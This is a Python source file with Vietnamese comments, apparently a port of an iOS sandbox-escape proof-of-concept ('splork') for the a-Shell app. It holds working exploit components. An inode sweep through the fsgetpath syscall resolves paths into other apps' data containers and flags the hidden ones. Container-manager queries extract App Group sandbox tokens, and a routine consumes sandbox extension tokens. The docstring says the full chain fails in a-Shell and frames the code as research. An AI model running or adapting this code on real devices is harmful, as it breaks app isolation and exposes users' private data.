#!/usr/bin/env python3
"""
splork_py - Python port của splork PoC cho iOS a-Shell.

Chạy:
    python3 splork_py.py info
    python3 splork_py.py sweep [max_inodes] [seconds]
    python3 splork_py.py cm <group> [part] [flags_hex]
    python3 splork_py.py bookmark <file.bm>
    python3 splork_py.py consume <token>

GHI CHÚ QUAN TRỌNG:
    a-Shell KHÔNG có App Group entitlement trong provisioning profile,
    nên chuỗi exploit đầy đủ KHÔNG thể hoàn thành trong a-Shell.
    Các phần dưới đây là những gì chạy được độc lập để test / nghiên cứu.
"""

import ctypes
import os
import struct
import sys
import time

# ---------------------------------------------------------------------------
# Global ctypes handles

_libc = ctypes.CDLL("libSystem.dylib", use_errno=True)
_libc.free.argtypes = [ctypes.c_void_p]
_libc.free.restype = None
_libc.syscall.restype = ctypes.c_long
_libc.statfs.argtypes = [ctypes.c_char_p, ctypes.c_void_p]
_libc.statfs.restype = ctypes.c_int

# ---------------------------------------------------------------------------
# fsgetpath — syscall thuần, CHẠY ĐƯỢC trong a-Shell

SYS_FSGETPATH = 557


class fsid_t(ctypes.Structure):
    _fields_ = [("val", ctypes.c_int32 * 2)]


def _statfs_fsid(path):
    """Trả về fsid_t cho volume chứa `path`, hoặc None."""
    class statfs_buf(ctypes.Structure):
        _fields_ = [
            ("f_bsize", ctypes.c_uint32),
            ("f_iosize", ctypes.c_int32),
            ("f_blocks", ctypes.c_uint64),
            ("f_bfree", ctypes.c_uint64),
            ("f_bavail", ctypes.c_uint64),
            ("f_files", ctypes.c_uint64),
            ("f_ffree", ctypes.c_uint64),
            ("f_fsid", fsid_t),
            ("f_owner", ctypes.c_uint32),
            ("f_type", ctypes.c_int32),
            ("f_flags", ctypes.c_uint32),
            ("f_fssubtype", ctypes.c_uint32),
            ("f_fstypename", ctypes.c_char * 16),
            ("f_mntonname", ctypes.c_char * 1024),
            ("f_mntfromname", ctypes.c_char * 1024),
            ("f_flags_ext", ctypes.c_uint32),
            ("f_reserved", ctypes.c_uint32 * 7),
        ]
    buf = statfs_buf()
    r = _libc.statfs(ctypes.c_char_p(path.encode()), ctypes.byref(buf))
    if r != 0:
        return None
    return buf.f_fsid


def fsgetpath(fsid, objid, buflen=1024):
    """syscall(SYS_fsgetpath, buf, buflen, &fsid, objid) -> path hoặc None."""
    buf = ctypes.create_string_buffer(buflen)
    n = _libc.syscall(
        ctypes.c_int(SYS_FSGETPATH),
        buf,
        ctypes.c_size_t(buflen),
        ctypes.byref(fsid),
        ctypes.c_uint64(objid),
    )
    if n < 0:
        return None
    return buf.value.decode("utf-8", errors="replace")


def inode_sweep(max_inodes=20000, seconds=10.0):
    """Port của hd_inode_sweep. Duyệt inode 1..max_inodes qua fsgetpath."""
    fsid = None
    for p in ("/private/var/mobile", "/private/var", "/"):
        fsid = _statfs_fsid(p)
        if fsid is not None:
            print(f"[sweep] fsid từ {p}")
            break
    if fsid is None:
        print("[sweep] statfs thất bại cho mọi fallback")
        return []

    home = os.path.expanduser("~")
    t0 = time.time()
    cats = {}
    paths = []
    tried = resolved = hidden = 0

    for ino in range(1, max_inodes + 1):
        if time.time() - t0 > seconds:
            break
        tried += 1
        p = fsgetpath(fsid, ino)
        if p is None:
            continue
        resolved += 1
        try:
            exists = os.path.lexists(p)
        except OSError:
            exists = False
        if not exists:
            hidden += 1

        if p.startswith("/private/var/mobile/Containers/Data/Application/"):
            cat = "other apps' data containers"
        elif p.startswith("/private/var/mobile/Containers/Shared/AppGroup/"):
            cat = "app groups"
        elif p.startswith("/private/var/mobile/Library/"):
            cat = "user Library"
        elif p.startswith("/private/var/mobile/Media/"):
            cat = "user Media"
        elif home and p.startswith(home):
            cat = "our own container"
        else:
            cat = "other"
        c = cats.setdefault(cat, [0, 0, []])
        c[0] += 1
        if not exists:
            c[1] += 1
            if len(c[2]) < 8:
                c[2].append(p)
        paths.append((ino, p, exists))

    elapsed = time.time() - t0
    print(f"[sweep] {tried} tried, {resolved} resolved, {hidden} hidden, {elapsed:.2f}s")
    for cat, (total, hid, samples) in sorted(cats.items(), key=lambda kv: -kv[1][0]):
        print(f"  {cat:34s} total={total:6d}  hidden={hid:5d}")
        for s in samples[:3]:
            print(f"      hidden: {s}")
    return paths


# ---------------------------------------------------------------------------
# containermanager — gọi được nhưng trả rỗng nếu thiếu App Group

_CM = None
_XPC = None


def _load_cm():
    global _CM
    if _CM is not None:
        return _CM or None
    try:
        cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    except OSError as e:
        print(f"[cm] không load được containermanager: {e}")
        _CM = False
        return None

    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]

    if hasattr(cm, "container_query_get_single_result"):
        cm.container_query_get_single_result.restype = ctypes.c_void_p
        cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    if hasattr(cm, "container_object_get_path"):
        cm.container_object_get_path.restype = ctypes.c_char_p
        cm.container_object_get_path.argtypes = [ctypes.c_void_p]
    if hasattr(cm, "container_copy_sandbox_token"):
        cm.container_copy_sandbox_token.restype = ctypes.c_void_p
        cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]

    _CM = cm
    return cm


def _load_xpc():
    global _XPC
    if _XPC is not None:
        return _XPC or None
    try:
        x = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    except OSError as e:
        print(f"[xpc] không load được xpc: {e}")
        _XPC = False
        return None

    x.xpc_array_create.restype = ctypes.c_void_p
    x.xpc_array_create.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    x.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    x.xpc_string_create.restype = ctypes.c_void_p
    x.xpc_string_create.argtypes = [ctypes.c_char_p]
    _XPC = x
    return x


def cm_query_single(group, part, flags):
    """Chạy 1 class-7 query cho `group`. Trả về (path, token)."""
    cm = _load_cm()
    if not cm:
        return None, None
    xpc = _load_xpc()
    if not xpc:
        return None, None

    q = cm.container_query_create()
    if not q:
        print("[cm] container_query_create trả NULL")
        return None, None

    try:
        cm.container_query_set_class(q, 7)
        arr = xpc.xpc_array_create(None, 0)
        s = xpc.xpc_string_create(group.encode())
        xpc.xpc_array_append_value(arr, s)
        cm.container_query_set_group_identifiers(q, arr)
        cm.container_query_operation_set_part(q, part)
        cm.container_query_operation_set_flags(q, flags)

        if not hasattr(cm, "container_query_get_single_result"):
            print("[cm] container_query_get_single_result không tồn tại")
            return None, None

        obj = cm.container_query_get_single_result(q)
        if not obj:
            print("[cm] get_single_result = NULL (không có kết quả — gần như chắc chắn do thiếu entitlement)")
            return None, None

        path = None
        if hasattr(cm, "container_object_get_path"):
            p = cm.container_object_get_path(obj)
            path = p.decode() if p else None

        token = None
        if hasattr(cm, "container_copy_sandbox_token"):
            tp = cm.container_copy_sandbox_token(obj)
            if tp:
                token = ctypes.string_at(tp).decode(errors="replace")
                _libc.free(tp)

        return path, token
    finally:
        cm.container_query_free(q)


# ---------------------------------------------------------------------------
# Bookmark blob parser (pure Python — port trực tiếp từ BMRead32/BMKeyOffset)

def _bm_read32(data, off):
    return struct.unpack_from("<I", data, off)[0]


def bm_key_offset(bm, hdr, key):
    toc_off = _bm_read32(bm, hdr)
    for _ in range(8):
        if toc_off == 0:
            break
        t = hdr + toc_off
        nxt = _bm_read32(bm, t + 12)
        count = _bm_read32(bm, t + 16)
        if count > 256:
            return -1
        for i in range(count):
            e = t + 20 + i * 12
            k = _bm_read32(bm, e)
            o = _bm_read32(bm, e + 4)
            if k == key:
                return o
        toc_off = nxt
    return -1


def bm_record_for(bm, key):
    if len(bm) < 16:
        return None, None
    hdr = _bm_read32(bm, 12)
    if hdr < 16 or hdr > len(bm):
        return None, None
    off = bm_key_offset(bm, hdr, key)
    if off == -1:
        return None, None
    base = hdr + off
    length = _bm_read32(bm, base)
    typ = _bm_read32(bm, base + 4)
    if base + 8 + length > len(bm):
        return None, None
    return typ, bm[base + 8:base + 8 + length]


def bm_all_keys(bm):
    out = {}
    if len(bm) < 16:
        return out
    hdr = _bm_read32(bm, 12)
    if hdr < 16 or hdr > len(bm):
        return out
    toc_off = _bm_read32(bm, hdr)
    for _ in range(8):
        if toc_off == 0:
            break
        t = hdr + toc_off
        nxt = _bm_read32(bm, t + 12)
        count = _bm_read32(bm, t + 16)
        if count > 256:
            break
        for i in range(count):
            e = t + 20 + i * 12
            k = _bm_read32(bm, e)
            typ, rec = bm_record_for(bm, k)
            if rec is not None:
                out[k] = (typ, rec)
        toc_off = nxt
    return out


# ---------------------------------------------------------------------------
# sandbox extension consume/release

def sandbox_extension_consume(token):
    try:
        fn = _libc.sandbox_extension_consume
    except AttributeError:
        print("[sandbox] sandbox_extension_consume không có trong libSystem")
        return -1
    fn.argtypes = [ctypes.c_char_p]
    fn.restype = ctypes.c_int64
    return fn(token.encode() + b"\0")


def sandbox_extension_release(handle):
    try:
        fn = _libc.sandbox_extension_release
    except AttributeError:
        return -1
    fn.argtypes = [ctypes.c_int64]
    fn.restype = ctypes.c_int
    return fn(handle)


# ---------------------------------------------------------------------------
# Entitlements (best-effort — sẽ rỗng trong a-Shell)

def get_app_groups():
    import re
    groups = []

    try:
        sec = ctypes.CDLL("/System/Library/Frameworks/Security.framework/Security")
        sec.SecTaskCreateFromSelf.restype = ctypes.c_void_p
        sec.SecTaskCreateFromSelf.argtypes = [ctypes.c_void_p]
        sec.SecTaskCopyValueForEntitlement.restype = ctypes.c_void_p
        sec.SecTaskCopyValueForEntitlement.argtypes = [
            ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p,
        ]

        cf = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")
        cf.CFStringCreateWithCString.restype = ctypes.c_void_p
        cf.CFStringCreateWithCString.argtypes = [
            ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32,
        ]
        cf.CFArrayGetCount.restype = ctypes.c_long
        cf.CFArrayGetCount.argtypes = [ctypes.c_void_p]
        cf.CFArrayGetValueAtIndex.restype = ctypes.c_void_p
        cf.CFArrayGetValueAtIndex.argtypes = [ctypes.c_void_p, ctypes.c_long]
        cf.CFStringGetCString.restype = ctypes.c_bool
        cf.CFStringGetCString.argtypes = [
            ctypes.c_void_p, ctypes.c_char_p, ctypes.c_long, ctypes.c_uint32,
        ]
        cf.CFRelease.argtypes = [ctypes.c_void_p]
        cf.CFRelease.restype = None

        task = sec.SecTaskCreateFromSelf(None)
        if task:
            key = cf.CFStringCreateWithCString(
                None, b"com.apple.security.application-groups", 0x08000100)
            val = sec.SecTaskCopyValueForEntitlement(task, key, None)
            if val:
                n = cf.CFArrayGetCount(val)
                buf = ctypes.create_string_buffer(256)
                for i in range(n):
                    s = cf.CFArrayGetValueAtIndex(val, i)
                    if cf.CFStringGetCString(s, buf, 256, 0x08000100):
                        groups.append(buf.value.decode())
                cf.CFRelease(val)
            if key:
                cf.CFRelease(key)
            cf.CFRelease(task)
    except Exception as e:
        print(f"[entitlements] SecTask thất bại: {e}")

    if not groups:
        for base in [
            os.path.dirname(os.path.abspath(sys.argv[0])),
            os.path.dirname(os.path.abspath(sys.executable)),
            os.getcwd(),
        ]:
            prov = os.path.join(base, "embedded.mobileprovision")
            if os.path.exists(prov):
                try:
                    with open(prov, "rb") as f:
                        raw = f.read()
                    m = re.search(
                        rb"<key>com\.apple\.security\.application-groups</key>\s*<array>(.*?)</array>",
                        raw, re.S,
                    )
                    if m:
                        for sm in re.findall(rb"<string>([^<]+)</string>", m.group(1)):
                            groups.append(sm.decode())
                        break
                except Exception as e:
                    print(f"[entitlements] đọc profile thất bại: {e}")
    return groups


# ---------------------------------------------------------------------------
# CLI

def _cmd_info():
    print(f"uid: {os.getuid()}")
    print(f"pid: {os.getpid()}")
    print(f"home: {os.path.expanduser('~')}")
    print(f"python: {sys.version}")
    print(f"argv0: {sys.argv[0]}")
    print(f"app groups: {get_app_groups()}")
    try:
        print(f"uname: {os.uname()}")
    except Exception:
        pass


def _cmd_cm(args):
    if not args:
        print("usage: cm <group> [part] [flags_hex]")
        return
    group = args[0]
    part = int(args[1]) if len(args) > 1 else 3
    flags = int(args[2], 16) if len(args) > 2 else 0x8100000000
    print(f"[cm] query group={group} part={part} flags=0x{flags:x}")
    path, token = cm_query_single(group, part, flags)
    print(f"[cm] path={path}")
    if token:
        print(f"[cm] token={token[:120]}... ({len(token)} bytes)")
    else:
        print("[cm] token=None")


def _cmd_bookmark(args):
    if not args:
        print("usage: bookmark <file.bm>")
        return
    with open(args[0], "rb") as f:
        bm = f.read()
    keys = bm_all_keys(bm)
    print(f"[bookmark] {len(bm)} bytes, {len(keys)} keys")
    for k in sorted(keys):
        typ, rec = keys[k]
        print(f"  0x{k:04x}/0x{typ:04x}/{len(rec)}B  {rec[:32]!r}")


def _cmd_consume(args):
    if not args:
        print("usage: consume <token>")
        return
    h = sandbox_extension_consume(args[0])
    print(f"handle={h}")
    if h >= 0:
        r = sandbox_extension_release(h)
        print(f"release={r}")


def _cmd_sweep(args):
    max_inodes = int(args[0]) if len(args) > 0 else 20000
    seconds = float(args[1]) if len(args) > 1 else 10.0
    inode_sweep(max_inodes, seconds)


def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else "info"
    args = sys.argv[2:]
    dispatch = {
        "info": lambda a: _cmd_info(),
        "sweep": _cmd_sweep,
        "cm": _cmd_cm,
        "bookmark": _cmd_bookmark,
        "consume": _cmd_consume,
    }
    fn = dispatch.get(cmd)
    if fn:
        fn(args)
    else:
        print(__doc__)


if __name__ == "__main__":
    main()
